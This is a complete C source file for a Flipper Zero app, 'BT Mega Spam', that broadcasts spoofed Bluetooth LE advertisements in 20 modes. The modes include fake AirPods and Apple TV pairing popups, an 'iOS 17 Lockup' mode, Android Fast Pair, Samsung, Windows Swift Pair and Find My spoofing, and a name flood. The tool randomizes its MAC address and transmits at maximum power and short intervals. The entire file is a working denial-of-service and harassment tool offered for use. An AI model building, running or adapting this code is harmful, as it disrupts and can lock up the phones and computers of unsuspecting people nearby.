/* BT Mega Spam - 20-mode BLE spammer for Flipper Zero.
 * Single-file build. Uses the official furi_hal_bt_extra_beacon API.
 * Packet layouts: Willy-JL / ECTO-1A / Spooks4576 (Xtreme ble_spam),
 * simondankelmann (Bluetooth-LE-Spam), dwgx (random MAC idea).
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_bt.h>
#include <furi_hal_power.h>
#include <furi_hal_random.h>
#include <extra_beacon.h>
#include <gui/gui.h>
#include <gui/elements.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <bt/bt_service/bt.h>
#include <stdio.h>
#include <string.h>

#define TAG "BtMegaSpam"
#define SPAM_MAX_PACKET 31
#define SPAM_MODE_COUNT 20

typedef enum {
    ModeKindPair,
    ModeKindNearby,
    ModeKindFastPair,
    ModeKindEasySetup,
    ModeKindSwiftPair,
    ModeKindFindMy,
    ModeKindNameFlood,
    ModeKindSink,
} ModeKind;

typedef struct {
    const char* name;
    ModeKind kind;
    uint8_t param;
} SpamMode;

static const SpamMode modes[SPAM_MODE_COUNT] = {
    {"ALL / SINK",       ModeKindSink,      0x00},
    {"AirPods Pro",      ModeKindPair,      0x0E},
    {"AirPods 3",        ModeKindPair,      0x13},
    {"AirPods Max",      ModeKindPair,      0x0A},
    {"Powerbeats Pro",   ModeKindPair,      0x03},
    {"Beats Buds",       ModeKindPair,      0x11},
    {"Beats Fit Pro",    ModeKindPair,      0x14},
    {"Apple TV Setup",   ModeKindNearby,    0x01},
    {"Apple TV Pair",    ModeKindNearby,    0x06},
    {"HomePod Setup",    ModeKindNearby,    0x0B},
    {"New iPhone",       ModeKindNearby,    0x09},
    {"New iPad",         ModeKindNearby,    0x0A},
    {"Apple Watch",      ModeKindNearby,    0x0D},
    {"iOS 17 Lockup",    ModeKindPair,      0x75},
    {"Android FastPair", ModeKindFastPair,  0x00},
    {"Samsung Buds",     ModeKindEasySetup, 0x0E},
    {"Samsung Watch",    ModeKindEasySetup, 0x0F},
    {"Windows SwiftPair", ModeKindSwiftPair, 0x00},
    {"Find My",          ModeKindFindMy,    0x10},
    {"Name Flood",       ModeKindNameFlood, 0x00},
};

static const char* flood_names[] = {
    "AirPods Pro", "Galaxy Buds", "Free WiFi", "Samsung TV", "JBL Flip 6",
    "Pixel Buds", "Tesla Model 3", "Mi Band 8", "Sony WH-1000XM5",
    "Xbox Controller", "Tile Mate", "SmartTag2",
};

/* ---------- packet builders ---------- */

static uint8_t build_pair(uint8_t model, uint8_t* out) {
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x01, 0x02, 0x20, 0x0E, 0x20,
        0xAA, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[9] = model;
    return sizeof(base);
}

static uint8_t build_nearby(uint8_t action, uint8_t* out) {
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0x01, 0x10, 0x20, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[6] = action;
    furi_hal_random_fill_buf(&out[8], 3);
    return sizeof(base);
}

static uint8_t build_fastpair(uint8_t* out) {
    uint8_t model[3];
    furi_hal_random_fill_buf(model, sizeof(model));
    const uint8_t pkt[12] = {
        0x03, 0x03, 0x2C, 0xFE, 0x06, 0x16, 0x2C, 0xFE,
        model[0], model[1], model[2], 0x00,
    };
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_easysetup(uint8_t role, uint8_t* out) {
    uint8_t pkt[28] = {
        0x1B, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01,
        0xFF, 0x00, 0x00, 0x43, 0x02, role,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    furi_hal_random_fill_buf(&pkt[17], 4);
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_swiftpair(uint8_t* out) {
    static const char* names[] = {"Flip", "AirPods", "MX Keys", "Xbox Pad"};
    const char* n = names[furi_hal_random_get() % COUNT_OF(names)];
    uint8_t nl = (uint8_t)strlen(n);
    uint8_t i = 0;
    out[i++] = 0x03;
    out[i++] = 0x03;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = nl + 3;
    out[i++] = 0x16;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = 0x01;
    out[i++] = 0x06;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

static uint8_t build_findmy(uint8_t status, uint8_t* out) {
    const uint8_t head[8] = {0x1E, 0xFF, 0x4C, 0x00, 0x12, 0x19, 0x10, status};
    memcpy(out, head, sizeof(head));
    furi_hal_random_fill_buf(&out[8], SPAM_MAX_PACKET - 8);
    return SPAM_MAX_PACKET;
}

static uint8_t build_nameflood(uint8_t* out) {
    const char* n = flood_names[furi_hal_random_get() % COUNT_OF(flood_names)];
    uint8_t nl = (uint8_t)strlen(n);
    if(nl > 27) nl = 27;
    uint8_t i = 0;
    out[i++] = 0x02;
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = nl + 1;
    out[i++] = 0x09;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

static uint8_t payload_build(uint8_t mode_index, uint8_t* out) {
    if(mode_index >= SPAM_MODE_COUNT) mode_index = 0;
    const SpamMode* m = &modes[mode_index];

    switch(m->kind) {
    case ModeKindPair:
        return build_pair(m->param, out);
    case ModeKindNearby:
        return build_nearby(m->param, out);
    case ModeKindFastPair:
        return build_fastpair(out);
    case ModeKindEasySetup:
        return build_easysetup(m->param, out);
    case ModeKindSwiftPair:
        return build_swiftpair(out);
    case ModeKindFindMy:
        return build_findmy(m->param, out);
    case ModeKindNameFlood:
        return build_nameflood(out);
    case ModeKindSink:
    default: {
        uint8_t pick = 1 + (uint8_t)(furi_hal_random_get() % (SPAM_MODE_COUNT - 1));
        return payload_build(pick, out);
    }
    }
}

/* ---------- state ---------- */

typedef struct {
    Gui* gui;
    ViewPort* view_port;
    FuriTimer* anim_timer;
    FuriThread* thread;
    FuriMutex* mutex;
    NotificationApp* notification;
    Bt* bt;

    GapExtraBeaconConfig base_config;

    volatile bool running;
    volatile bool exiting;
    uint8_t mode;
    uint8_t power;
    uint8_t interval;
    uint32_t sent;
    uint32_t start_tick;
    uint8_t phase;
} SpamApp;

static const struct {
    const char* label;
    GapAdvPowerLevelInd level;
} powers[] = {
    {"MAX", GapAdvPowerLevel_6dBm},
    {"+4", GapAdvPowerLevel_4dBm},
    {"0", GapAdvPowerLevel_0dBm},
    {"-8", GapAdvPowerLevel_Neg8_85dBm},
    {"-20", GapAdvPowerLevel_Neg19_75dBm},
};
#define POWER_COUNT COUNT_OF(powers)

static const uint16_t intervals[] = {20, 30, 50, 100, 200, 500};
#define INTERVAL_COUNT COUNT_OF(intervals)

/* ---------- drawing ---------- */

static void draw_text_fit(
    Canvas* canvas,
    uint8_t x,
    uint8_t y,
    const char* str,
    uint8_t max_w,
    Font font) {
    canvas_set_font(canvas, font);
    if(canvas_string_width(canvas, str) <= max_w) {
        canvas_draw_str(canvas, x, y, str);
        return;
    }
    char buf[24];
    size_t len = strlen(str);
    if(len > sizeof(buf) - 1) len = sizeof(buf) - 1;
    memcpy(buf, str, len);
    buf[len] = 0;
    while(len > 0 && canvas_string_width(canvas, buf) > max_w) {
        len--;
        buf[len] = 0;
    }
    canvas_draw_str(canvas, x, y, buf);
}

static void draw_bt_rune(Canvas* canvas, uint8_t cx, uint8_t cy) {
    canvas_draw_line(canvas, cx, cy - 7, cx, cy + 7);
    canvas_draw_line(canvas, cx, cy - 7, cx + 4, cy - 3);
    canvas_draw_line(canvas, cx + 4, cy - 3, cx - 4, cy + 3);
    canvas_draw_line(canvas, cx, cy + 7, cx + 4, cy + 3);
    canvas_draw_line(canvas, cx + 4, cy + 3, cx - 4, cy - 3);
}

static void draw_waves(Canvas* canvas, uint8_t cx, uint8_t cy, uint8_t phase) {
    for(uint8_t i = 0; i < 3; i++) {
        uint8_t r = 9 + ((phase + i * 5) % 15);
        canvas_draw_circle(canvas, cx, cy, r);
    }
}

static void draw_battery(Canvas* canvas, uint8_t pct) {
    canvas_draw_frame(canvas, 112, 2, 13, 8);
    canvas_draw_box(canvas, 125, 4, 2, 4);
    uint8_t fill = (uint8_t)((pct * 9) / 100);
    if(fill) canvas_draw_box(canvas, 113, 3, fill, 6);
}

static void draw_callback(Canvas* canvas, void* ctx) {
    SpamApp* app = ctx;
    furi_mutex_acquire(app->mutex, FuriWaitForever);

    bool running = app->running;
    uint8_t mode = app->mode;
    uint8_t power = app->power;
    uint8_t interval = app->interval;

    canvas_set_color(canvas, ColorWhite);
    canvas_draw_box(canvas, 0, 0, 128, 64);

    canvas_set_color(canvas, ColorBlack);
    canvas_draw_box(canvas, 0, 0, 128, 12);
    canvas_set_color(canvas, ColorWhite);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 10, "BT MEGA SPAM");
    draw_battery(canvas, furi_hal_power_get_pct());
    canvas_set_color(canvas, ColorBlack);

    if(running) draw_waves(canvas, 16, 26, app->phase);
    draw_bt_rune(canvas, 16, 26);
    if(running) {
        canvas_draw_disc(canvas, 16, 26, 2);
    } else {
        canvas_invert_color(canvas);
        canvas_draw_disc(canvas, 16, 26, 2);
        canvas_invert_color(canvas);
    }

    draw_text_fit(canvas, 32, 23, modes[mode].name, 90, FontPrimary);

    char idx[12];
    snprintf(idx, sizeof(idx), "%02u/%02u", mode + 1, SPAM_MODE_COUNT);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str_aligned(canvas, 126, 33, AlignRight, AlignBottom, idx);

    draw_text_fit(canvas, 32, 33, running ? "spamming" : "ready", 62, FontSecondary);

    canvas_draw_line(canvas, 3, 38, 125, 38);

    uint32_t pps = 0;
    if(running && app->start_tick) {
        uint32_t dt = (furi_get_tick() - app->start_tick) / 1000;
        if(dt > 0) pps = app->sent / dt;
    }
    char line[40];
    snprintf(
        line,
        sizeof(line),
        "PWR %s  INT %ums  %lup/s",
        powers[power].label,
        (unsigned)intervals[interval],
        (unsigned long)pps);
    draw_text_fit(canvas, 3, 47, line, 122, FontSecondary);

    elements_button_left(canvas, "mode");
    elements_button_center(canvas, running ? "STOP" : "START");
    elements_button_right(canvas, "mode");

    furi_mutex_release(app->mutex);
}

/* ---------- worker ---------- */

static int32_t spam_thread(void* ctx) {
    SpamApp* app = ctx;
    uint8_t packet[SPAM_MAX_PACKET];

    while(true) {
        furi_mutex_acquire(app->mutex, FuriWaitForever);
        bool running = app->running;
        uint8_t mode = app->mode;
        uint8_t power = app->power;
        uint8_t interval = app->interval;
        GapExtraBeaconConfig cfg = app->base_config;
        furi_mutex_release(app->mutex);

        if(!running) break;

        uint8_t len = payload_build(mode, packet);
        uint16_t iv = intervals[interval];

        cfg.adv_power_level = powers[power].level;
        cfg.min_adv_interval_ms = iv;
        cfg.max_adv_interval_ms = iv + iv / 2;
        furi_hal_random_fill_buf(cfg.address, sizeof(cfg.address));

        if(!furi_hal_bt_extra_beacon_set_config(&cfg)) {
            FURI_LOG_E(TAG, "set_config failed");
        }
        if(!furi_hal_bt_extra_beacon_set_data(packet, len)) {
            FURI_LOG_E(TAG, "set_data failed");
        }
        if(!furi_hal_bt_extra_beacon_start()) {
            FURI_LOG_E(TAG, "start failed");
        }

        furi_thread_flags_wait(1, FuriFlagWaitAny, iv);

        furi_hal_bt_extra_beacon_stop();

        furi_mutex_acquire(app->mutex, FuriWaitForever);
        app->sent++;
        furi_mutex_release(app->mutex);
    }

    return 0;
}

/* ---------- control ---------- */

static void start_spam(SpamApp* app) {
    if(app->running) return;
    app->sent = 0;
    app->start_tick = furi_get_tick();
    app->running = true;
    notification_message(app->notification, &sequence_display_backlight_enforce_on);
    notification_message(app->notification, &sequence_blink_start_cyan);
    furi_thread_start(app->thread);
}

static void stop_spam(SpamApp* app) {
    if(!app->running) return;
    app->running = false;
    furi_thread_flags_set(furi_thread_get_id(app->thread), 1);
    furi_thread_join(app->thread);
    notification_message(app->notification, &sequence_blink_stop);
    notification_message(app->notification, &sequence_display_backlight_enforce_auto);
}

static void input_callback(InputEvent* event, void* ctx) {
    SpamApp* app = ctx;
    if(event->type != InputTypeShort && event->type != InputTypeRepeat) return;

    furi_mutex_acquire(app->mutex, FuriWaitForever);

    bool need_restart = false;

    switch(event->key) {
    case InputKeyOk:
        if(event->type == InputTypeShort) {
            if(app->running) {
                furi_mutex_release(app->mutex);
                stop_spam(app);
                view_port_update(app->view_port);
                return;
            }
            start_spam(app);
        }
        break;
    case InputKeyLeft:
    case InputKeyRight:
        if(app->running) need_restart = true;
        if(event->key == InputKeyRight) {
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
        } else {
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
        }
        break;
    case InputKeyUp:
        app->power = (app->power + 1) % POWER_COUNT;
        break;
    case InputKeyDown:
        app->power = (app->power + POWER_COUNT - 1) % POWER_COUNT;
        break;
    case InputKeyBack:
        app->exiting = true;
        furi_mutex_release(app->mutex);
        return;
    default:
        break;
    }

    furi_mutex_release(app->mutex);

    if(need_restart) {
        stop_spam(app);
        start_spam(app);
    }
    view_port_update(app->view_port);
}

static void anim_timer_callback(void* ctx) {
    SpamApp* app = ctx;
    app->phase = (app->phase + 1) % 60;
    view_port_update(app->view_port);
}

/* ---------- entry ---------- */

int32_t bt_mega_spam_app(void* p) {
    UNUSED(p);

    GapExtraBeaconConfig prev_cfg;
    const GapExtraBeaconConfig* prev_ptr = furi_hal_bt_extra_beacon_get_config();
    if(prev_ptr) memcpy(&prev_cfg, prev_ptr, sizeof(prev_cfg));
    uint8_t prev_data[EXTRA_BEACON_MAX_DATA_SIZE];
    uint8_t prev_len = furi_hal_bt_extra_beacon_get_data(prev_data);
    bool prev_active = furi_hal_bt_extra_beacon_is_active();

    SpamApp* app = malloc(sizeof(SpamApp));
    memset(app, 0, sizeof(SpamApp));
    app->mutex = furi_mutex_alloc(FuriMutexTypeNormal);

    app->bt = furi_record_open(RECORD_BT);
    bt_disconnect(app->bt);
    furi_hal_bt_ensure_c2_mode(BleGlueC2ModeStack);

    app->base_config.adv_channel_map = GapAdvChannelMapAll;
    app->base_config.adv_power_level = GapAdvPowerLevel_6dBm;
    app->base_config.address_type = GapAddressTypeRandom;
    app->base_config.min_adv_interval_ms = 20;
    app->base_config.max_adv_interval_ms = 30;
    furi_hal_random_fill_buf(app->base_config.address, 6);

    app->power = 0;
    app->interval = 0;
    app->mode = 1;

    app->notification = furi_record_open(RECORD_NOTIFICATION);
    app->thread = furi_thread_alloc_ex("BtMegaSpam", 3072, spam_thread, app);

    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);

    app->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    app->anim_timer = furi_timer_alloc(anim_timer_callback, FuriTimerTypePeriodic, app);
    furi_timer_start(app->anim_timer, 100);

    while(!app->exiting) {
        furi_delay_ms(100);
    }

    furi_timer_stop(app->anim_timer);
    furi_timer_free(app->anim_timer);

    stop_spam(app);

    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);

    furi_thread_free(app->thread);

    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
    if(prev_ptr) furi_hal_bt_extra_beacon_set_config(&prev_cfg);
    furi_hal_bt_extra_beacon_set_data(prev_data, prev_len);
    if(prev_active) furi_hal_bt_extra_beacon_start();

    furi_record_close(RECORD_BT);
    furi_mutex_free(app->mutex);
    free(app);
    return 0;
}
